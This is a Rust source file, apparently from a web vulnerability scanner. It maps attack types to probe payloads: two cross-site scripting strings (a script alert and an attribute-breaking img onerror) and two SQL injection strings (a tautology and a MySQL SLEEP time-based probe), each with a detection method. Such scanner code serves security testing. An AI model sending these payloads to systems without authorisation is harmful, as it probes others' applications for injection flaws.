extern crate alloc;

use alloc::{string::String, vec::Vec};
use alloc::vec;

use crate::value_objects::AttackType;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PayloadDetection {
    Reflection,
    SqlError,
    TimeBased,
    BooleanDiff,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Payload {
    pub attack_type: AttackType,
    pub value: String,
    pub description: String,
    pub detect: PayloadDetection,
}

pub fn payloads_for(attack: AttackType) -> Vec<Payload> {
    match attack {
        AttackType::Xss => vec![
            Payload {
                attack_type: AttackType::Xss,
                value: "<script>alert(1)</script>".into(),
                description: "basic".into(),
                detect: PayloadDetection::Reflection,
            },
            Payload {
                attack_type: AttackType::Xss,
                value: "\"><img src=x onerror=alert(1)>".into(),
                description: "attr break".into(),
                detect: PayloadDetection::Reflection,
            },
        ],
        AttackType::SqlInjection => vec![
            Payload {
                attack_type: AttackType::SqlInjection,
                value: "' OR '1'='1".into(),
                description: "tautology".into(),
                detect: PayloadDetection::SqlError,
            },
            Payload {
                attack_type: AttackType::SqlInjection,
                value: "' AND SLEEP(3)--".into(),
                description: "time mysql".into(),
                detect: PayloadDetection::TimeBased,
            },
        ],
        _ => Vec::new(),
    }
}
